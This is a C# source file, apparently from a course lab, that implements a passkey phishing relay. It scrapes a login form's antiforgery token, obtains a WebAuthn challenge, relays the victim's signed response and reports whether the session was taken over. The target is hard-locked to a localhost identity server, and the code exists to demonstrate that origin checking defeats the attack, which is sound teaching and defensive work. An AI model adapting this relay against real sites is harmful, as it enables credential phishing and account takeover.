// Relay de la página de passkey (T19, US-02 ❌5): el servidor del atacante pide el challenge
// al servidor de identidad, el navegador de la víctima lo firma en esta página y el relay
// reenvía la respuesta al inicio de sesión. Es el phishing con proxy contra el que protege
// la lista fija de origins (RS-12).
using System.Collections.Concurrent;
using System.Net;
using System.Security.Cryptography;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using Microsoft.Extensions.Options;

namespace CryptoLab.AttackPage;

/// <summary>Configuración de la página de ataque, sección <c>AttackPage</c>.</summary>
public sealed class AttackPageOptions
{
    /// <summary>Nombre de la sección en appsettings.</summary>
    public const string SectionName = "AttackPage";

    /// <summary>
    /// Único origen al que el relay puede hablar: el servidor de identidad del laboratorio,
    /// en su puerto fijo (requirements.md, pregunta 8; RNF-10).
    /// </summary>
    public const string AllowedIdentityOrigin = "https://localhost:7101";

    /// <summary>Origen del servidor de identidad al que el relay lleva la respuesta.</summary>
    public string IdentityOrigin { get; set; } = "";

    /// <summary>Indica si <paramref name="origin"/> es <see cref="AllowedIdentityOrigin"/>, con o sin "/" final.</summary>
    /// <remarks>
    /// El relay es un phishing con proxy que funciona: pide el challenge y reenvía la
    /// respuesta de la passkey. Si aceptara cualquier URL https, la herramienta del curso
    /// serviría contra un sitio real (H-10). Por eso no se compara solo el esquema ni el
    /// host: se exige el texto exacto, sin usuario, ruta ni otro puerto.
    /// </remarks>
    public static bool IsAllowedIdentityOrigin(string? origin) =>
        origin is not null
        && (string.Equals(origin, AllowedIdentityOrigin, StringComparison.Ordinal)
            || string.Equals(origin, AllowedIdentityOrigin + "/", StringComparison.Ordinal));
}

/// <summary>Challenge que el relay obtuvo y el id con el que el navegador lo devuelve.</summary>
/// <param name="RelayId">Id aleatorio de la sesión del relay.</param>
/// <param name="OptionsJson">Opciones de <c>navigator.credentials.get</c>, tal como las da Identity.</param>
public sealed record RelayChallenge(string RelayId, string OptionsJson);

/// <summary>Lo que respondió el servidor de identidad a la respuesta reenviada.</summary>
/// <param name="Accepted"><c>true</c> si abrió sesión: el ataque habría funcionado.</param>
/// <param name="Status">Código HTTP del POST al inicio de sesión.</param>
/// <param name="Detail">Texto para la página, en español.</param>
public sealed record RelayResult(bool Accepted, int Status, string Detail);

/// <summary>
/// Hace de navegador del atacante frente al servidor de identidad: una cookie por intento,
/// el token antiforgery del formulario de inicio y el challenge de passkey.
/// </summary>
/// <remarks>
/// El antiforgery no frena este ataque: el atacante pide su propio formulario y su propio
/// token. Lo que lo frena es que la respuesta firmada lleva en <c>clientDataJSON</c> el
/// origin de esta página, y el servidor solo acepta <c>https://localhost:7101</c>
/// (RS-12, POC 0001 sorpresa S2).
/// </remarks>
public sealed partial class PasskeyRelay
{
    /// <summary>
    /// Vida de un intento. El challenge de Identity vence antes (5 minutos por omisión),
    /// así que no tiene sentido guardar más.
    /// </summary>
    private static readonly TimeSpan Lifetime = TimeSpan.FromMinutes(5);

    private readonly ConcurrentDictionary<string, Attempt> _attempts = new(StringComparer.Ordinal);
    private readonly Uri _identity;
    private readonly TimeProvider _time;
    private readonly ILogger<PasskeyRelay> _logger;

    /// <summary>Crea el relay hacia el servidor de identidad configurado.</summary>
    public PasskeyRelay(IOptions<AttackPageOptions> options, TimeProvider time, ILogger<PasskeyRelay> logger)
    {
        ArgumentNullException.ThrowIfNull(options);
        _identity = new Uri(options.Value.IdentityOrigin);
        _time = time;
        _logger = logger;
    }

    /// <summary>Abre el formulario de inicio de sesión y pide un challenge de passkey.</summary>
    public async Task<RelayChallenge> StartAsync(CancellationToken cancellationToken)
    {
        Purge();
        var client = NewClient();
        try
        {
            var html = await client.GetStringAsync(new Uri("/Account/Login", UriKind.Relative), cancellationToken);
            var token = AntiforgeryField().Match(html);
            if (!token.Success)
            {
                throw new HttpRequestException("El formulario de inicio no traía token antiforgery.");
            }

            using var request = new HttpRequestMessage(HttpMethod.Post, "/Account/PasskeyRequestOptions");
            // Mismo header que pone PasskeySubmit.razor.js con el token del formulario.
            request.Headers.Add("RequestVerificationToken", token.Groups[1].Value);
            using var response = await client.SendAsync(request, cancellationToken);
            response.EnsureSuccessStatusCode();
            var options = await response.Content.ReadAsStringAsync(cancellationToken);

            var id = Convert.ToHexString(RandomNumberGenerator.GetBytes(16));
            _attempts[id] = new Attempt(client, token.Groups[1].Value, _time.GetUtcNow());
            _logger.LogInformation("Relay: el servidor de identidad entregó un challenge de passkey.");
            return new RelayChallenge(id, options);
        }
        catch
        {
            client.Dispose();
            throw;
        }
    }

    /// <summary>Envía la respuesta firmada al inicio de sesión, como lo haría el formulario.</summary>
    public async Task<RelayResult> SubmitAsync(string relayId, string credentialJson, CancellationToken cancellationToken)
    {
        if (!_attempts.TryRemove(relayId, out var attempt) || Expired(attempt))
        {
            attempt?.Client.Dispose();
            return new RelayResult(false, 0, "El intento venció. Vuelve a pulsar el botón.");
        }

        using var client = attempt.Client;
        // Los nombres son los del formulario "login" de Login.razor y de PasskeySubmit.
        using var form = new FormUrlEncodedContent(
        [
            new("_handler", "login"),
            new("__RequestVerificationToken", attempt.Token),
            new("Input.Email", ""),
            new("Input.Password", ""),
            new("Input.Passkey.CredentialJson", credentialJson),
        ]);
        using var response = await client.PostAsync(new Uri("/Account/Login", UriKind.Relative), form, cancellationToken);
        var status = (int)response.StatusCode;
        var location = response.Headers.Location?.ToString() ?? "";
        // El inicio exitoso redirige fuera de /Account/Login. Un fallo vuelve a pintar el
        // formulario con su error (200) o lo redirige a sí mismo.
        var accepted = status is >= 300 and < 400
            && !location.Contains("/Account/Login", StringComparison.OrdinalIgnoreCase);
        _logger.LogInformation(
            "Relay: el servidor de identidad respondió {StatusCode} a la respuesta firmada en esta página; sesión abierta: {Accepted}.",
            status,
            accepted);

        if (accepted)
        {
            return new RelayResult(true, status, "El servidor de identidad abrió la sesión: el atacante quedó con ella.");
        }

        var body = await response.Content.ReadAsStringAsync(cancellationToken);
        // Blazor escribe la "ó" como entidad HTML: se busca la parte sin acentos del mensaje de Login.razor.
        var detail = body.Contains("no se pudo iniciar sesi", StringComparison.OrdinalIgnoreCase)
            ? "El servidor de identidad respondió: «Error: no se pudo iniciar sesión.»"
            : $"El servidor de identidad no abrió la sesión (HTTP {status}).";
        return new RelayResult(false, status, detail);
    }

    private HttpClient NewClient()
    {
        // Una cookie por intento: la del antiforgery y la del estado del challenge son
        // del atacante, no de la víctima (su navegador nunca habla con el servidor de identidad aquí).
        var handler = new SocketsHttpHandler
        {
            CookieContainer = new CookieContainer(),
            UseCookies = true,
            AllowAutoRedirect = false,
        };
        return new HttpClient(handler, disposeHandler: true)
        {
            BaseAddress = _identity,
            Timeout = TimeSpan.FromSeconds(15),
        };
    }

    private bool Expired(Attempt attempt) => _time.GetUtcNow() - attempt.Created > Lifetime;

    private void Purge()
    {
        foreach (var (id, attempt) in _attempts)
        {
            if (Expired(attempt) && _attempts.TryRemove(id, out _))
            {
                attempt.Client.Dispose();
            }
        }
    }

    [GeneratedRegex("<input[^>]*name=\"__RequestVerificationToken\"[^>]*value=\"([^\"]+)\"")]
    private static partial Regex AntiforgeryField();

    private sealed record Attempt(HttpClient Client, string Token, DateTimeOffset Created);
}

/// <summary>Rutas del relay que usa <c>passkey.js</c>.</summary>
public static class PasskeyRelayEndpoints
{
    /// <summary>Cuerpo de <c>/relay/submit</c>.</summary>
    /// <param name="RelayId">Id que devolvió <c>/relay/options</c>.</param>
    /// <param name="Credential">La respuesta del navegador, ya en JSON.</param>
    public sealed record SubmitRequest(string RelayId, string Credential);

    /// <summary>Publica <c>/relay/options</c> y <c>/relay/submit</c>.</summary>
    public static void Map(WebApplication app)
    {
        ArgumentNullException.ThrowIfNull(app);

        app.MapPost("/relay/options", async (PasskeyRelay relay, ILogger<PasskeyRelay> logger, CancellationToken cancellationToken) =>
        {
            try
            {
                var challenge = await relay.StartAsync(cancellationToken);
                return Results.Json(new JsonObject
                {
                    ["relayId"] = challenge.RelayId,
                    ["options"] = JsonNode.Parse(challenge.OptionsJson),
                });
            }
            catch (HttpRequestException exception)
            {
                logger.LogWarning(exception, "Relay: no se pudo pedir el challenge.");
                return Results.Problem("El servidor del atacante no pudo hablar con el servidor de identidad. ¿Está arriba?", statusCode: StatusCodes.Status502BadGateway);
            }
        });

        app.MapPost("/relay/submit", async (SubmitRequest body, PasskeyRelay relay, ILogger<PasskeyRelay> logger, CancellationToken cancellationToken) =>
        {
            if (string.IsNullOrEmpty(body.RelayId) || string.IsNullOrEmpty(body.Credential))
            {
                return Results.Problem("Falta el id del intento o la respuesta.", statusCode: StatusCodes.Status400BadRequest);
            }

            try
            {
                return Results.Json(await relay.SubmitAsync(body.RelayId, body.Credential, cancellationToken));
            }
            catch (HttpRequestException exception)
            {
                logger.LogWarning(exception, "Relay: no se pudo reenviar la respuesta.");
                return Results.Problem("El servidor del atacante no pudo hablar con el servidor de identidad.", statusCode: StatusCodes.Status502BadGateway);
            }
        });
    }
}
